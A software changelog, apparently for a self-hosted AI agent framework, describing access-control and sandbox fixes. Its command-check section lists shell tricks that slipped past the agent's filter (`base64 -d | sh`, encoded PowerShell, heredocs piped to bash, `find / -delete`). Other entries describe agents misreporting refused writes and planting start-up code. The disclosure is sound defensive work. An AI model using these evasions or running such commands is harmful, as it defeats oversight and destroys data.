- **Only an admin can change where requests go, the vision and browser-agent models, and
  the instance's secrets and limits.** A settings save by any signed-in account could change
  them:
  - the Veyllo endpoint (`veyllo_base_url`): every Veyllo request, the image lane among
    them, then went to an address of their choice with the instance's Veyllo key;
  - the vision and browser-agent lanes (`vision_provider`, `vision_model`,
    `browser_agent_provider`, `browser_agent_model` and the other `vision_` settings),
    pointing them, for every account, at a provider of their choice on the instance's key;
  - the encryption keys and the memory database addresses (`memory_db_url`,
    `memory_db_owner_url`), and the config's format version, which re-ran the settings
    migrations;
  - the timeouts (`api_timeout_*`, `tool_timeout_seconds`, `browser_timeout_seconds` and
    the other run-time bounds), the server mode, the upload scans and the security log
    retention;
  - who a workflow runs as (`workflow_identity_injection`: `legacy` ran every saved
    workflow as the machine owner), the agent's guardrails the Security dashboard reports
    (`plan_gate_enabled`, `proactive_reply_mutation_gate_enabled`,
    `ask_first_drain_gate_enabled`) and the task overwrite guard, the skill threat rescan
    and the cleanup ages (`gc_*`);
  - the folder the server's TLS keys are written to (`vaf_home`): pointed at their own
    folder, the account could then read the server key and the CA key. A non-admin save
    now keeps only the settings VAF declares, so no setting the code reads without
    declaring it can be set that way either.

  A non-admin save now leaves all of them unchanged. `memory_db_owner_url`, which can hold
  the database owner's password, is no longer shown to non-admin accounts. Values already
  stored are kept: check Settings, AI & Model if other people use this VAF, and check
  `veyllo_base_url` in `config.json` (no screen shows it; the default is
  `https://api.veyllo.app/v1`). The warnings that quote a stored model or provider now
  always stay one line in the terminal and the backend log.

- **A settings save no longer removes mail accounts.** The page sends what it shows back,
  and a non-admin's page shows only their own mail accounts: changing only the language
  removed the admin's mail accounts and replaced every other account's. A hand-written save
  could also point another account's mail server at a host of their choice, which then
  received that account's mail password or sign-in. The mail account lists now change only
  through the mail setup, and an account's channel switches only through its own toggles
  and the pairings, never through a settings save.
- **GitHub connections are per account.** A settings save could turn on write access for
  the admin's GitHub account and empty another account's list, and every account could see
  every connected GitHub login. The lists now change only through Connections, GitHub, and
  each account sees only its own.

- **Speech downloads are checked before they are used.** VAF now checks the Piper speech
  program, the Piper voices, the speaker recognition models and the model that notices when
  you have finished speaking against known checksums before using them. A download that
  does not match is thrown away and what you had stays as it was. A Piper you already have
  is replaced once (about 19 to 27 MB) if it is not the version this release expects. The
  speaker recognition model you have is downloaded once more (26.5 MB): its publisher
  renewed the file, and the renewed one gives the same results.
- **Commands nobody confirmed no longer reach a network share.** The host shell (`host_bash`)
  and `python_exec` now refuse a network share or Windows device path (`\\server\share`,
  `\\?\UNC\...`, `file://server/...`) in a coding agent run or a workflow step, where nobody
  confirms the command: on Windows, opening a share on another computer sends your account's
  login to it. The refusal names the path, so the agent can ask you for it. In the chat the
  confirmation dialog shows it as "share path" and runs it on a yes. Other network access from
  those runs (downloads, local services) is unchanged.
- **Two browser tasks at once no longer mix two accounts on the shared browser.** With more
  than one browser task allowed at a time (`VAF_BROWSER_MAX_PARALLEL`), a task of another
  account now waits for the shared browser until the running ones end. Before, it ran beside
  them in the same browser: it cleared the other task's browser and could receive its
  downloads. Two tasks of one account run side by side only when they use the same saved
  login session; a task that starts with a clean browser waits for the others (and they for
  it), because its start used to log the running task out of every site. A task that is
  still starting is no longer refused when another task finishes, and other parts of VAF no
  longer take the browser from a task that is still running. A browser task that never got
  the browser (handed to a workflow's child process, or refused because the browser was in
  use elsewhere) no longer moves the browser's downloads to the account that used it
  before, while someone else's task is downloading there.
- **The coding agent no longer treats a refused file as read or written.** When the file tools
  refused a write or an edit (a project's `.env`, a file in `.git` or `node_modules`, VAF's own
  data, or a file outside your account's folders), the coding agent used to tell itself the file
  was created and listed it as created in its summary, in the task list and as a download in the
  chat. When they refused a read, it showed the refused file's contents in the live code view.
  Now the agent gets the refusal, the file is not listed, and the live view shows nothing; the
  same refusal three times in a row ends the run with that reason. The live code view and the
  terminal's change preview now open only a file the agent's file tools may read or write. A
  successful write to a file whose name contains "locked", "blocked" or "failed", and a read of a
  file that starts with a word like "Failed" or "Cannot", are no longer counted as errors. A
  relative path the coding agent reads now means a file in its project, as it already did for
  writes. A file the operating system refuses to open now answers as a failed read everywhere,
  instead of a bare system message the agents took for the file's text. Needs a restart of VAF
  for coding runs inside VAF's own process.
- **Pictures in replies no longer load from other servers.** A picture in a reply, a Markdown
  file's preview, an attached Markdown document or a model card now loads only when it is a
  file on your VAF; a picture from anywhere else shows as a link with a picture icon that you
  can open yourself, so merely viewing a reply can no longer send anything to a foreign
  server. In the Document Editor such a picture shows as a blocked placeholder, and the file
  is saved as it was. Embedded frames in a Markdown document are left out, a research report
  no longer loads table background pictures, and a PDF exported from a Markdown file keeps only
  pictures from your VAF and pictures stored inside the file itself. Model card links now open
  in a new tab and look like links.
- **On Windows, VAF no longer contacts a network share named in a file address.** Opening a
  file through VAF with a share path (`\\server\share\...`), in the web interface, through
  the agent's file tools, the coding agent's commits and its checks before it writes or reads
  a file, or as a project folder for the coding agent, its version history, its git tools,
  its project notes, its workspace shell or a sandbox environment, used to make VAF connect
  to that server and offer it your Windows login before the request was refused; such paths
  are now refused straight away. A file name with a drive letter inside it (`folder/Z:/x`) is refused the same
  way. The coding agent's commit tool now takes file names relative to the project folder.
  Commands the agent runs in the host shell are not covered by this. Needs a restart
  of VAF.
- **The agent's git and project notes tools stay in folders you may use.** `git_init`,
  `git_add_commit`, `git_status`, `git_log`, `update_codex` and `add_memory` used to work in
  any folder the agent named, in a chat, on a messenger, in an automation or a workflow: a
  user account could read another account's commit history, commit into its project or leave
  notes there, and a call that named no folder worked in the folder VAF runs from. They now
  work only in a folder the account may use (its own projects and shared room folders);
  administrators keep every folder except the home directory, the standard folders
  themselves, VAF's own data and VAF's code, so a call that names no folder while VAF runs
  from its own folder is refused and asks for the project folder. A folder named with `~`
  is now used exactly as checked, the project notes are no longer written or read through a
  link in a project's `.vaf` folder (one that pointed at your shell start file or at another
  account's file), and the session goal and task list tools no longer write into a folder the
  agent names. Background thinking runs no longer create a repository or project notes.
  The git tools, project history and rollback and the coding agent now run git in the very
  folder that was checked, so a program of the account that replaces its project folder with
  a link no longer redirects git's history or commits; project notes no longer leave an empty
  `.vaf` folder in another folder, and git no longer runs on a repository above the checked
  folder when that folder has no repository of its own.
  - On Linux with bubblewrap, git and the coding agent's shell now also check, inside their
    own private view and before anything runs, that the folder they got is the one that was
    checked, so such a program can no longer redirect them for that moment either. A sandbox
    environment with a project folder checks the folder before and after each start, a
    restart included, and runs nothing in it otherwise.
  - Hooks that a project's git configuration defines (possible since git 2.54) no longer run
    when VAF calls git there; before, they ran on every call, even a status check.
  - What changes in a coding run: git can no longer write outside the project folder (for
    example `git worktree add` into another folder fails with "Read-only file system") or
    reach the network (a large file stored with git-lfs that is not on this computer yet
    cannot be downloaded there; fetch it with git first), your own global ignore file still
    keeps the files it lists out of the agent's commits, and each git call takes about 12 ms
    longer.
  - What stays open: on macOS and Windows, on Linux without a working bubblewrap, and for a
    git worktree you created with `git worktree add`, git still runs on the folder's name.
    With Docker Desktop or another Docker in a virtual machine, the shell's Docker fallback
    and sandbox environments are not checked. With a Docker that runs containers under
    another user (rootless Docker), environments with a project folder may be refused; this
    is not measured. On SELinux hosts, SELinux relabels a folder swapped in at the very
    moment an environment starts. And on every Linux host, a program the agent put into an
    environment as root runs when the environment starts, before the check: if a folder was
    swapped in at that very moment, it can reach that folder for about a tenth of a second,
    until the check stops the environment.
  - Where bubblewrap is installed but cannot start (inside a container, for example), the
    coding agent's shell now uses its Docker fallback, or says why no sandbox is available,
    instead of failing every command.

  Needs a restart of VAF.
- **A code review reads only the project that was checked.** The code review of the coding
  agent, of the main agent and of `vaf audit` now reads the project's files, its review rules
  and its saved review notes only in the folder it settled on when it started, and fails
  instead of going on when that folder is replaced with a link, moved away or replaced by
  another folder while it runs, or when git refuses to work there (the reason says why). Before, a program of the account that swapped its project
  folder for a link could have another account's code sent to the model, or leave review
  notes in another project. For developers building on VAF: `vaf.code_audit` takes
  `expect_folder=`, a failed `vaf.run_project_git` says which failure it was in its `kind`
  ("refused", "timeout", "no_git", "no_folder", "error"), and `vaf.open_for_write` takes
  `dir_fd=` to write relative to a folder handle you hold. Needs a restart of VAF.
- **The agent's file tools stay out of VAF's own data and your shell start files.** Reading
  VAF's data and settings folders (messages, mail, contacts, key files, the MCP server list,
  tool permissions, and in Docker mode the configuration folder) is now refused for every
  account, the owner included; skills, workflows and custom tools stay readable. Writing the
  home directory's configuration (files and folders whose name starts with a dot, such as
  `~/.bashrc`, `~/.config` or `~/.local`, plus macOS launch agents and the Windows app-data
  folders) is refused too; change those in a terminal, or let the agent use its host shell,
  which asks first. A chat whose stored project folder belongs to another account no longer
  shows or uses that folder, and the coding agent's shell and git helpers check their folder
  against the caller on every call. The shell a workflow step runs does the same, for the
  person who started the workflow, in every way a workflow is started.

- **Text from others can no longer send commands to your terminal.** Messages in agent
  rooms, from the Veyllo App, from contacts, results of sub-agents, code audit reports, and
  model replies steered by a web page or a mail could carry escape sequences that a terminal
  obeys. The terminal app, the plain terminal modes, `vaf a2a`, `vaf run -p`, `vaf audit`,
  `vaf env` (except `vaf env exec` and `vaf env logs`, which show a program's own output
  unchanged, colours included, also for a program the agent started), the log lines and the
  JSON outputs now remove or escape them, so such text cannot change the window title, clear
  the screen, reset the terminal or write to your clipboard. A tool's coloured output shows
  as plain text instead of colour codes. The text itself is kept as it was sent. The
  browser agent's step lines ("Next goal") no longer appear on the plain terminal; they show
  in the browser window, as before. When two browser runs overlap, each browser window now
  shows only its own run's steps; before, one person could see the steps of another person's
  run. New for developers who build on VAF: `vaf.terminal_text`.
- **Text from others can no longer turn itself into links or hidden text in the terminal.**
  Markup such as `[link=https://...]label[/link]` or `[conceal]...[/conceal]` became a link
  with an address you did not see, or invisible text, in the plain terminal modes and the
  CLI commands. Such text now shows as written. It could come from:
  - a model reply, `vaf debug`'s answer or a sub-agent's result;
  - a mail or messenger preview in `vaf inbox`, a session or automation name;
  - a web page title in the progress lines, a scanned skill, a workflow's name;
  - a commit message `vaf git` suggests or lists.

  VAF's own links to files it created stay clickable: a link is kept only when it points to
  a file on this computer and its label is the path it opens, so a link to another machine
  or a network share is never kept. Neither is a link whose label is partly hidden, by
  `[conceal]` or by a background colour, so it cannot open a different file than the one
  you read.
- **The command check reads a command the way bash reads it.** Host commands, the coding
  agent's shell and SSH commands are now also checked where a command used to hide from the
  check: inside braces, `if`/`for`/`while`/`case` and functions, after a comment that holds
  an apostrophe, after a heredoc with any delimiter (`<<.`, `<<1`, `<<$'EOF'`, also one
  without its closing line), inside `$'...'` strings, across line continuations, behind a
  redirection in front of the program (`>f mkfs x`), in text piped into a shell by `echo`,
  `printf`, `yes`, a subshell, `bash -c` or a heredoc (`cat <<'EOF' | bash`), also from double quotes
  nested in other quotes, and in the commands `env -S`, `watch`, `trap`, `find -exec` and
  `find -delete` run. A program named by a variable, a glob or a brace
  expansion, decoded text piped into a shell (`base64 -d | sh`) and PowerShell's
  `-EncodedCommand` are refused, and each refusal names the plain way to write the command.
  These refusals hold in every lane, also after a yes in the chat. Everyday commands that are
  refused now, and how to write them instead:
  - `$EDITOR notes.md`, `$PYTHON -m pytest`, `"$PYTHON" -m pytest`, `${CC:-gcc} -o app app.c`,
    `$SHELL -c '...'`: write the program out (`python3 -m pytest`).
  - `$HOME/.local/bin/uv sync`: `"$HOME/.local/bin/uv" sync` or `~/.local/bin/uv sync`.
  - `for t in black ruff; do $t --version; done`: write each command.
  - `exec "$@"`, `nohup "$CMD" &`: write the program out.
  - `eval "$cmd"`, `bash -c "$cmd"`, `echo "$SCRIPT" | bash`: write the command itself out,
    or save the text to a file, read it, then run the file.
  - `rm -rf ~/.cache/$X`, `rm -rf "$HOME/$X"`, `/var/tmp/$USER` and the like (a variable after
    a protected folder; an empty variable deletes that folder): write the path out.
  - `./build/*/tool`: write the path out.
  - An extglob group with a `!` or a glob in it (`ls !(*.tmp)`, `ls @(*.py|*.txt)` with
    extglob on): list the globs (`ls *.py *.txt`).
  - A word a shell brace-expands where its options stand (`bash {a,b}.sh`): write the words
    out.
  - A shell's `-c` script given as a tilde path where the command may set HOME, or as `~+`
    or a directory-stack entry (`HOME=/tmp/h bash -c ~/x.sh`, `source env.sh; bash -c
    ~/x.sh`, `bash -c ~+/x.sh`, also inside `sh -c '...'`), also beside a word with braces
    anywhere in the command (`mkdir -p out/{bin,lib} && bash -c ~/build.sh`), or under a
    user name that starts with a digit (`bash -c ~2fa/x.sh`): write the path out
    (`bash /home/me/x.sh`), or leave out the `-c` (`bash ~/build.sh`).
  - An option word with a variable in it before more than 63 words (`x=c; bash -c$x w0 ...
    w63`): write the option out.
  - Text piped into a shell whose input is redirected from a variable (`echo '...' | bash <
    "$f"`): leave out the pipe, the shell reads the file.
  - `... | base64 -d | sh`, `xxd -r -p | sh`, `... | rev | sh`: decode into a file, read it,
    then run it.
  - `powershell -EncodedCommand ...` (also `-enc`, `-e`, `-ec`): `-Command` with the text.
  - `xargs -I{} sh -c '... {} ...'` and `xargs sh -c` without a script: hand the item over as
    an argument (`xargs -I{} sh -c 'black "$1"' _ {}`) or run the program directly
    (`xargs -I{} black {}`).
  - An unquoted heredoc whose body holds a backtick span with a variable, such as a template
    literal (`` fetch(`/api/${id}`) ``): quote the delimiter (`<<'EOF'`).
  - An inline script fed to a shell through a heredoc that names its programs by variables
    (`$INSTALL_CMD`): write it to a file and run the file.
  - A script fed to a shell through an unquoted heredoc or a double-quoted here-string with a
    variable in it (`bash <<EOF` ... `echo $NAME`, `bash <<< "echo $NAME"`): bash fills the
    variable in before the shell reads the script, so quote it (`<<'EOF'`, `<<< '...'`) and
    the shell reads the variable itself (export a variable the script needs, a variable
    that is not exported is empty there), or escape it (`\$NAME`).
  - `uv run "$TOOL" ...`, `find ... -exec "$TOOL" ...` (a program named by a variable that a
    runner or find starts): write the program out.
  - On Windows, cmd.exe's `for %i in (*.txt) do ...`: use PowerShell
    (`powershell -Command "Get-ChildItem *.txt | ForEach-Object { ... }"`).
  - An array with `;`, `|`, `&`, `<`, `>` or `(` unquoted between its parentheses
    (`arr=(a;b)`, a syntax error after which bash runs the next line): quote the element
    (`arr=('a;b')`).
  - `printf` piped into a shell with a directive other than `%s`, `%b`, `%c` or `%q`
    (`printf '%d ...' 3 | bash`, `%(...)T`): print the script with `%s`, or write it out.
  - An assignment whose subscript holds a command substitution, `$'...'` or quotes nested
    in a `${...}`, also inside single quotes, which an indexed array still expands, together
    with a blank or `;` outside them (`a[$(cmd) ;x]=1`, `a[ '${ x; }' ]=1`): put the whole
    index into a variable first (`i="$(cmd) ;x"; a[$i]=1`).
  - Thousands of `[` opened without their `]` where a command starts (`a[` repeated): close
    each one, or quote it.
  - `$'...'` in arithmetic or in the word of a double-quoted `${...}` that decodes to a
    substitution, a quote or a backslash (`(( $'\x24(cmd)' ))`, `"${x:$'\x27'}"`,
    `"${y:-$'\x24(cmd)'}"`), also inside double quotes or a heredoc: bash runs the decoded
    text, so write it out.
  - A quoted variable as the script of a shell fed on its input, unless it is a plain
    `"$NAME"` the command never mentions again (`a=-s; ... | sh "$a"`, `... | bash "$1"`,
    `bash "${x:---}"`, `bash "$(echo -)"`, `bash "$x"-s`): write the script's name out. A
    variable the command does not set (`printf '%s\n' "$ans" | bash "$S"`) passes as before.
  - A shell fed a script on its input whose output it sends elsewhere, piped into another
    shell (`bash <<< '...' >/dev/null | bash`): the script could write to any descriptor, so
    it is read as printing into the pipe; leave out the `| bash`.
  - A long script nested several levels deep (`eval '... bash -c "..."'`, tens of kilobytes
    at each level): write the inner script to a file and run the file, when it does not need
    to change the calling shell (a `cd` or a variable set by `eval` stays in that shell; one
    in `bash file` does not).

  `find / -delete` and `find / -exec rm -rf {} +` are refused too; a `find` with a test
  before its `-exec` (`find ~ -name '*.tmp' -exec rm -rf {} +`) passes as before. Takes
  effect after a restart of VAF.

## [0.1.0a36] - 2026-11-09

### Added

- **Veyllo App: chat with your agent in the Veyllo App, from anywhere through the Veyllo relay
  or directly over your own network or VPN.** Pair the app with your own account by QR code in
  Settings, Connections, Veyllo App, in a step-by-step setup window like the other connections,
  after your 2FA code, and choose the relay or the local way there. The relay only carries
  end-to-end encrypted traffic of paired devices; the web UI and the API stay private. Messages
  your agent sends while the device is away arrive when it connects again, with a push notice
  through the relay. Manage devices with `vaf devices` and the relay with `vaf relay`;
  `vaf health` and `vaf doctor` report on both. Your agent can also hand tasks to your Veyllo
  App (`user_phone`). The Veyllo App can be your main messenger in Settings. Your paired
  devices are listed under Settings, Account, where you can remove one; admins switch the relay,
  renew its key or sign the installation out of it in Settings, Connections, Veyllo App, in the
  relay section of the 2FA code step. Its card stands first under Communication.
- **Veyllo App: the app's own agent can ask your agent.** When the app is connected, its agent
  can hand your agent a task and read the answer; only the device that asked gets that answer.
  Your agent's chat shows such a task as coming from the app's agent, not from you. What only
  you can do in VAF's web UI does not run on it (timers, the browser agent, the sandbox
  environments, shell commands, SSH and FTP, building custom tools and workflows); the app's
  agent is told it can be done there. Actions without a confirmation card need your own
  confirmation, which its request cannot carry: tasks for the Veyllo App, storing a credential,
  agent rooms, the librarian, the Python sandbox, messages to your own messengers, and changes
  to your contacts, notes and settings. They do not run either, and the app's agent is told
  that VAF did not do it. Nor does a request write or change your files directly: writing,
  editing and downloading files, documents, saving to cloud storage, and git and GitHub are
  refused; only a few tools still write their own fixed output file, such as the research
  report and the code audit's result. Memories saved on its request are marked and read back
  as the app agent's.
- **Veyllo App: confirm in the Veyllo App what the app's agent asked for.** When the app's agent
  asks your agent for a coder run, an automation, a workflow, a skill or identity change, or a
  mail or WhatsApp message to somebody else, nothing happens until you confirm it on a card in
  the app; the card shows exactly what will run. No, or no answer within 10 minutes, and it
  does not run (a message then still waits as a draft in the web UI). The pairing window now
  also says that the app's agent processes your agent's answers with the app's chat model.
- **DeepSeek: choose how long the model thinks before it answers.** Settings > AI & Model has a
  **DeepSeek thinking effort** setting (Standard, Low, High, Max), also available as the config
  key `deepseek_reasoning_effort`. It applies to every DeepSeek call, whichever job makes it
  (chat, sub-agents, the Thinker, the browser agent, the voice call, a failover backup, the
  coder), and the setting is shown whenever a DeepSeek key is set or any job uses DeepSeek.
  Standard keeps DeepSeek's default (`high`). `vaf models config deepseek_reasoning_effort`
  refuses any other value instead of storing one DeepSeek would reject. Higher levels think
  longer and use more output tokens, which DeepSeek bills.
- **Mail to addresses in other scripts.** Addresses such as `иван@пример.рф` or
  `alice@bücher.de` can now be sent to: the domain goes out in its punycode form, and an
  address with non-Latin letters before the @ is sent with the mail server's support for
  international addresses. Only addresses no mail server can deliver are refused, for example
  a domain with a full-width letter, and so is a send from an account whose server lacks that
  support. The mail window now says in your language why it refused a send, and draft cards
  still mark every character outside plain ASCII.

### Changed

- The setup windows for Discord, Telegram, Cloud and GitHub and the first-run setup show their
  numbered steps like the Veyllo App window: a finished step is a neutral circle with a check
  instead of a green one, and the current step has a ring, dark in the light theme and white in
  the dark theme.
- Draft cards in the web UI and confirmation cards in the Veyllo App now show a recipient's
  address or number first and never cut it, with the name after it. Characters outside plain
  ASCII in an address are marked (for example `⟨U+0430⟩` for a Cyrillic a), with the punycode
  of the domain beside it, so a look-alike address cannot pass for a real one. `vaf outbox
  list` no longer cuts addresses or file names, and no longer fails on a Windows console when
  a draft holds non-Latin text. A WhatsApp number may hold only digits and separators.
- Signing out every other device also removes your Veyllo App devices; they pair again. "Sign
  out all other devices" now says so, and asks in the app's own dialog.
- Answering a speaker confirmation on Discord now replies in the Discord channel the message
  came from.

### Fixed

- **A chat the AI provider refuses as too large answers anyway.** After a "request too large"
  answer, VAF summarizes the older part of the chat at once, keeps that chat below 60,000 tokens
  from then on, and asks the same question again by itself, once, so you do not have to send
  your message twice. Before, every further message of the chat was refused the same way.

- **Windows: a download that fails halfway no longer leaves a partial file.** Windows
  refuses to delete a file that is still open, so the half-written copy stayed in Downloads.

- **Windows: a stopped database no longer slows every Veyllo App message.** When the
  account store cannot be reached, VAF now waits 30 seconds before asking it again instead of
  trying on every message, which on Windows cost about two seconds each time.

- **Veyllo App: your agent answers you, not an old question of the app's agent.** A request
  of the agent in the Veyllo App now runs in a chat of its own beside your app chat. Before, it
  stayed in your app chat and read as your own open question, so a later message of yours could
  get an answer to that old request instead.

- **Veyllo API: VAF now respects your key's request limit.** When the Veyllo API reports the
  per-minute limit as used up, VAF sends nothing until the window resets, and after a 429 it
  waits exactly the time the API names (at most 10 minutes) instead of retrying early. The log
  shows one line while it waits ("Veyllo API limit reached, continuing in 41 s").

### Security

- **iCloud Drive is now only for this computer's owner, and only for the VAF Sync folder
  (macOS).** On a Mac, in every release from 0.1.0a0 to 0.1.0a35, another signed-in account
  could have its agent read any file VAF can read on that computer, the owner's iCloud Drive
  included. Linux and Windows installations are not affected. VAF now opens iCloud Drive only
  for the computer owner's account, and only for files inside "VAF Sync"; a link that leads out
  of it is refused. If background cloud sync was ever switched on while another account had an
  iCloud entry, the files in that account's cloud sync folder may have been copied into your
  iCloud Drive's "VAF Sync" folder, and that account may hold copies of what "VAF Sync"
  contained: look there for files you do not recognise. If you run VAF on a Mac with more than
  one account and cannot update yet, take `cloud_storage` away from every non-admin account
  and keep cloud sync off: Settings, Local Network, User management, hover the account's row
  and click the pencil (Edit User), then Access, Custom, untick `cloud_storage`, Save Changes.
  The user list can be edited only while Local Network is switched on.
- **Cloud accounts, cloud sync settings and cloud downloads are each account's own.** A
  settings save no longer changes anyone's list of connected cloud accounts (that happens only
  in Settings, Connections), and other accounts no longer see that list. The cloud sync
  settings, including the size limit and conflict policy of a manual sync, are admin-only; the
  manual sync now reads the same `cloud_sync_` settings as the background sync, and the
  hand-written `cloud_max_file_size` and `cloud_conflict_strategy` keys it used to read are
  ignored. An account other than the owner's can no longer make a cloud download (or
  `retrieve`) land in another folder of the computer, another account's files included, by
  turning its own Downloads folder or its project folder into a link, also not by swapping
  the link in while a download is under way; that download is refused and nothing is saved.
  The same holds for files downloaded in the sandbox browser, for every account: they are
  delivered only into an ordinary Downloads folder and never through a link; while the folder
  is not an ordinary one, nothing is delivered, and a copy that fails midway leaves no partial
  file. This applies on every platform except for one window on Windows: a link that is in
  place when the file is opened and removed again right after is not seen, and the file is
  written behind the link, VAF's own data included. That window is real, not narrow: with the
  Windows path simulated, a process swapping the link in a tight loop got about one write in
  six through (3370 of 20000). A refused write on Windows can also leave an empty file
  behind, because removing it again is best effort.
  For applications built on VAF,
  `vaf.open_for_write(path, expect_folder=...)` refuses a folder that was swapped for a link
  after you checked it.
- **The WhatsApp setup no longer sends its link code to an outside QR service.** Since
  0.1.0a0, and in every release up to 0.1.0a35, the setup window had its QR code drawn by a
  public web service (api.qrserver.com), so the linking value in each code, and the address of
  your VAF, reached that service while the code was on screen. VAF now draws the code itself,
  as it already did for the 2FA and Veyllo App codes, and linking works without internet access
  to anything but WhatsApp. A code is valid only for the seconds it is shown and holds no key to
  your messages. If the agent number shown under Settings, Connections, WhatsApp is not the
  phone you linked, use Reset and link again.

- **A malformed rate-limit value can no longer stall VAF.** The parser that reads the wait an
  AI provider names after a rate limit (a header, or the "try again in" phrase of the error
  message) could take minutes on some malformed values, and while it ran the whole VAF process
  stopped answering, the web interface included. It now refuses oversized values and reads any
  input in time proportional to its length (a few milliseconds for a 16 KiB error body). This
  affects every API provider.
- **The agent can no longer plant a custom tool or change VAF's settings through its file
  tools.** In every release up to and including 0.1.0a35, the file tools of the owner's
  account could write into the folders where VAF keeps its custom tools (Python it runs at
  every start), skills, workflows, MCP server list and tool permissions, from any chat,
  messenger, workflow or automation. That is now refused for every account, also when a file
  in the chat's folder is a link that points there; custom tools, skills and workflows are
  still made with their own tools, and reading is unchanged. Update, and if you are unsure,
  look through the `custom_tools` folder in VAF's data directory (on Linux
  `~/.local/share/vaf/custom_tools`) for tools you did not create.
  `~/.VAF` is now treated as `~/.vaf` on macOS and Windows. For applications built on VAF,
  `vaf.is_vaf_state(path)` and `vaf.open_for_write(path)` give the same answer and the same
  safe open.
- **A cloud download is saved only under a plain file name.** Whoever owns or shares a cloud
  file chooses its name, and Google Drive allows a `/` in it, so a name such as `../x` could
  save the download outside your Downloads folder. A name with a path in it, or one starting
  with a dot, is now refused and nothing is saved; the agent can still read the file's content
  with the `read` action of `cloud_storage`.
- **Cloud sync no longer saves a file outside its sync folder.** A remote file whose path would
  leave the local sync folder (a `..` in its name, or a path naming another folder) is now
  refused: that one file fails and is logged, and the rest of the sync goes on. The
  cloud-to-local direction of Cloud sync currently does not run at all, so files that appear
  in the cloud are not copied to your computer; use the `search`, `read` and `download` actions
  of `cloud_storage` to reach them instead.
- **The coding agent works only in folders the account may write.** On a machine with several
  accounts, a regular account's coding agent could be pointed at another account's project
  folder, by its path or by a path in the task, and read, change or roll back that project,
  including through its shell. It now refuses folders outside the account's own project folder
  and the shared folders of its rooms, and creates new projects there. A path named in the task
  that lies outside them falls back to the account's own folder. Administrators and
  single-user machines are unaffected.

## [0.1.0a35] - 2026-11-05

### Added

- **Local models can now run on vLLM as well as llama.cpp.** `vaf engine vllm` checks your
  hardware, installs a pinned vLLM into its own environment (it asks first; at least 2.8 GB to
  download), downloads a model (`Qwen3-4B-AWQ` or `Qwen3-8B-AWQ` by GPU memory, or any
  Hugging Face repo with `--model`), checks that it fits and switches the local engine;
  `vaf engine llama` switches back, `vaf engine` shows what this machine can run. llama.cpp
  stays the default. `vaf health` shows an `engine` row while vLLM is the engine.
  With an NVIDIA GPU, vLLM needs Linux, a Turing or newer card, an NVIDIA driver 580 or newer
  and a recent distribution (for example Ubuntu 20.04 on a PC, Ubuntu 22.04 on ARM); AMD GPUs
  are supported too (see below). VAF checks this first and tells you what to update. On
  Intel, Apple Silicon and Windows `vaf engine` says why not yet, and llama.cpp keeps running.
  The install uses a fixed list of package files shipped with VAF, so a new release of one of
  vLLM's dependencies can neither break nor change it.
  Settings > AI & Model now has an Engine choice for the local model, llama.cpp or vLLM, right
  above the model picker: it says whether this machine can run vLLM and why not, installs vLLM
  on request with its size and progress, picks a Hugging Face model (automatic by GPU memory or
  any repo), checks that it fits and switches back or removes vLLM. The first-run wizard and the
  terminal's full-screen settings offer the same choice, and Update and Repair shows the local
  engine. The provider is now called "Local (this machine)". A Settings page opened before a
  switch no longer writes the old engine back when saved, a vLLM model download shows in the
  download banner, and the banner's Cancel now also stops a download the page did not start.
  vLLM's automatic memory share now keeps about 3.3 GB of the card outside vLLM when the GPU
  drives a display (or VAF cannot tell), room for the screen and the programs already on it,
  which lowers the risk that the desktop freezes while vLLM runs; a share set by hand, or
  programs that take more GPU memory later, can still run the card out of memory. Settings >
  AI & Model has a GPU memory
  slider for vLLM (automatic by default, in percent with the size in GB, and whether the model
  fits at that value), also as `vaf engine vllm --gpu-share` and in the terminal's full-screen
  settings. Applying a new value starts vLLM once to check that it runs; the desktop tray
  then restarts vLLM with it right away, otherwise it takes effect with the next use of the
  local model.
- **vLLM engine on AMD GPUs.** `vaf engine vllm` and Settings now install vLLM's ROCm build on
  Linux with a Radeon RX 7900 or RX 9000, Ryzen AI 300 or MAX, or Instinct MI200, MI300 or
  MI350 GPU (ROCm 7.2 or newer, Python 3.12, glibc 2.39 or newer, for example Ubuntu 24.04),
  from a fixed, hash-checked list of package files like the NVIDIA build (at least 3.3 GB to
  download). Other AMD cards, a missing or older ROCm, an account outside the render and video
  groups and a missing Python 3.12 each get a sentence that says what to do.
- **`vaf providers` shows which provider and model handles each job**: chat, images, text
  recognition, the browser agent, sub-agents, background thinking, voice calls, speech and
  failover, with how each was decided (the main provider, followed, set by hand, off, or not
  available and why). A job that follows the main provider and that the main provider cannot
  do says so (DeepSeek cannot read images) instead of quietly sending your data to another
  provider. `vaf providers --json` prints the same rows as the new admin-only
  `POST /api/config/model-roles`.
- **Settings > AI & Model opens with "Who does what"**, an overview of which provider and
  model handles each job, grouped by area (answers and work, images and documents, speech,
  failover), the same rows as `vaf providers`. It names the primary provider first; a job
  that cannot run says why in a plain sentence (DeepSeek cannot read images). Click a job to
  change its provider and model right there; "All options" jumps to the full setting. The
  overview already shows changes you have not saved yet; Save still decides. The vision
  option no longer claims that leaving it empty shows an error: it uses the main provider
  when that one can read images.
- **Speech requests now wait in a fair queue.** One person with many requests no longer
  holds up the others: the local speech services answer one request at a time, and the next
  turn always goes to whoever was served least recently. Each person can have at most three
  requests waiting, so many open tabs cannot crowd everybody else out. A voice call shows
  its place and the expected wait, and a busy speech service says so (a spoken line or two
  low tones in the call, a short notice for dictation and read-aloud, a reply on Telegram)
  instead of going silent. A reply whose voice could not be made in time arrives as text,
  shown whole in the call window. Hanging up takes a waiting turn out of the line. Dictation
  with the local Whisper engine no longer freezes the app for everyone while it transcribes,
  and a Telegram voice note no longer stalls the other Telegram chats. `vaf health` reports
  each queue's length, wait and service time. For your own application, `vaf.ResourceQueue`
  puts any scarce resource behind the same fair queue.
- **Chat messages now take turns fairly too.** When several people write at once, the next
  answer goes to whoever was served least recently, so one person with many chats no longer
  holds up the others; within a chat, messages still run in the order you sent them. A message
  that has to wait shows its place in line and the expected wait under the dots ("In line
  for the agent: place 2, about 40 s"), also after a reload. `vaf health` also reports the
  chat queue and, with vLLM, how many requests wait in the engine.
- **The browser agent and the document preview wait their turn fairly too.** Browser runs
  on the shared browser take turns by person, one person can have at most two runs waiting,
  and a run that cannot get the browser in time says where it stood instead of only "busy";
  Stop now also ends a run that is still waiting for the browser. An Office document whose
  preview has to wait shows its place in the document viewer, and when the preview service
  is too busy the document opens in a simpler layout instead of waiting. `vaf health`
  reports both queues. For your own application, `vaf.resource_queue(..., listed=False)`
  keeps a queue that belongs to one person out of the health numbers.
- **Embedding: tell the generation rounds of a turn apart.** A new `round_start` event arrives
